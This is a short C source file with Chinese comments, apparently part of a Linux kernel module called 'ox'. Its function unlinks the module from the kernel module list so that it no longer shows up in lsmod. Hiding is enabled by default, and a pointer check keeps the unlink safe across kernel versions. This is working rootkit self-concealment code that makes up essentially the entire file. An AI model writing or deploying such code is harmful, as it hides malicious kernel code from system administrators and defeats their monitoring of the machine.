/* hide.c —— 模块自隐藏 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/list.h>
#include <linux/version.h>

#include "hide.h"

static int ox_hide = 1;
module_param(ox_hide, int, 0644);
MODULE_PARM_DESC(ox_hide, "1=从 module 链表摘除, lsmod 不可见(默认); 0=不隐藏(排查用)");

/*
 * list_del 会写 &THIS_MODULE->list 的 next/prev。
 * THIS_MODULE 指向模块文件里的 struct module 副本, 偏移由编译期头文件决定,
 * 跨小版本加载时该偏移可能与内核实际布局不一致, 直接操作会把相邻内存
 * 当成链表节点写坏。
 *
 * 所以先做一次最基本的内核地址合法性判断: 链表两端都必须是内核空间指针,
 * 且不能是 self loop 之外的异常值。任何一项不满足就跳过隐藏, 保证"能加载"
 * 优先于"能隐藏"。
 */
static bool ox_kernel_ptr(const void *p)
{
	unsigned long v = (unsigned long)p;

	return v >= 0xffff000000000000UL;
}

void ox_hide_module(void)
{
	struct list_head *next, *prev;

	if (!ox_hide)
		return;

	next = THIS_MODULE->list.next;
	prev = THIS_MODULE->list.prev;

	if (!ox_kernel_ptr(next) || !ox_kernel_ptr(prev) || next == &THIS_MODULE->list) {
		pr_warn("ox: hide skipped, module list looks inconsistent\n");
		return;
	}

	list_del(&THIS_MODULE->list);
	pr_info("ox: module hidden from lsmod\n");
}
